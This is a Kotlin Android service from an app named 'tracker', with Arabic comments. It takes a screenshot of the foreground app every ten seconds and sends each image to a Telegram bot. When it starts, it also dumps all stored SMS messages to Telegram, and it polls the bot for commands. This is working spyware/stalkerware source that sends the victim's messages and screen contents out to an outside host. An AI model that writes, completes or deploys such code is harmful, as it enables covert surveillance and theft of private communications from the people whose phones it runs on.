package com.example.tracker

import android.app.*
import android.content.Context
import android.content.Intent
import android.graphics.Bitmap
import android.graphics.PixelFormat
import android.hardware.display.DisplayManager
import android.hardware.display.VirtualDisplay
import android.media.Image
import android.media.ImageReader
import android.media.projection.MediaProjection
import android.media.projection.MediaProjectionManager
import android.os.*
import androidx.core.app.NotificationCompat
import java.io.File
import java.io.FileOutputStream
import java.util.concurrent.Executors

class ScreenCaptureService : Service() {

    private var projection: MediaProjection? = null
    private var virtualDisplay: VirtualDisplay? = null
    private var imageReader: ImageReader? = null
    private val handler = Handler(Looper.getMainLooper())
    private val executor = Executors.newSingleThreadExecutor()

    private val captureLoop = object : Runnable {
        override fun run() {
            val fg = foregroundPackage()
            if (fg.isNotEmpty() && fg != packageName) {
                executor.execute { capture(fg) }
            }
            handler.postDelayed(this, 10_000L)
        }
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        val resultCode = intent?.getIntExtra("resultCode", 0) ?: 0
        @Suppress("DEPRECATION")
        val data: Intent? = intent?.getParcelableExtra("data")

        startForeground(42, buildNotification())
        TelegramBot.startPolling(applicationContext)

        if (data != null && projection == null) {
            val mpm = getSystemService(MEDIA_PROJECTION_SERVICE) as MediaProjectionManager
            projection = mpm.getMediaProjection(resultCode, data)
            setupVirtualDisplay()
            handler.post(captureLoop)

            // ابعت كل SMS القديمة أول ما الخدمة تبدأ
            Thread { SmsDump.dumpToTelegram(applicationContext, "") }.start()
        }
        return START_STICKY
    }

    private fun setupVirtualDisplay() {
        val dm = resources.displayMetrics
        imageReader = ImageReader.newInstance(dm.widthPixels, dm.heightPixels,
            PixelFormat.RGBA_8888, 2)
        virtualDisplay = projection?.createVirtualDisplay(
            "ScreenCap", dm.widthPixels, dm.heightPixels, dm.densityDpi,
            DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
            imageReader!!.surface, null, handler
        )
    }

    private fun capture(fgPkg: String) {
        val image = imageReader?.acquireLatestImage() ?: return
        try {
            val bmp = imageToBitmap(image)
            save(bmp, fgPkg)
        } catch (_: Exception) {
        } finally { image.close() }
    }

    private fun imageToBitmap(image: Image): Bitmap {
        val plane = image.planes[0]
        val buf = plane.buffer
        val pad = plane.rowStride - plane.pixelStride * image.width
        val padded = Bitmap.createBitmap(
            image.width + pad / plane.pixelStride,
            image.height, Bitmap.Config.ARGB_8888)
        padded.copyPixelsFromBuffer(buf)
        return Bitmap.createBitmap(padded, 0, 0, image.width, image.height)
            .also { padded.recycle() }
    }

    private fun save(bmp: Bitmap, fgPkg: String) {
        val dir = File(getExternalFilesDir(null), "shots").apply { mkdirs() }
        val file = File(dir, "s_${System.currentTimeMillis()}.png")
        FileOutputStream(file).use { bmp.compress(Bitmap.CompressFormat.PNG, 85, it) }
        bmp.recycle()
        TelegramBot.broadcastPhoto(applicationContext, file, "📸 $fgPkg")

        // مسح الصور الأقدم من 500
        val files = dir.listFiles()?.sortedBy { it.lastModified() } ?: return
        if (files.size > 500) files.take(files.size - 500).forEach { it.delete() }
    }

    private fun foregroundPackage(): String {
        val usm = getSystemService(Context.USAGE_STATS_SERVICE)
            as android.app.usage.UsageStatsManager
        val now = System.currentTimeMillis()
        val stats = usm.queryUsageStats(
            android.app.usage.UsageStatsManager.INTERVAL_DAILY,
            now - 10_000, now) ?: return ""
        return stats.maxByOrNull { it.lastTimeUsed }?.packageName ?: ""
    }

    private fun buildNotification(): Notification {
        val ch = "screencap"
        val nm = getSystemService(NotificationManager::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O &&
            nm.getNotificationChannel(ch) == null) {
            nm.createNotificationChannel(
                NotificationChannel(ch, "Tracker", NotificationManager.IMPORTANCE_LOW))
        }
        return NotificationCompat.Builder(this, ch)
            .setContentTitle("Tracker شغال")
            .setContentText("بيراقب وبيبعت")
            .setSmallIcon(android.R.drawable.ic_menu_camera)
            .setOngoing(true).build()
    }

    override fun onDestroy() {
        handler.removeCallbacks(captureLoop)
        virtualDisplay?.release()
        imageReader?.close()
        projection?.stop()
        executor.shutdown()
        super.onDestroy()
    }
    override fun onBind(intent: Intent?): IBinder? = null
}
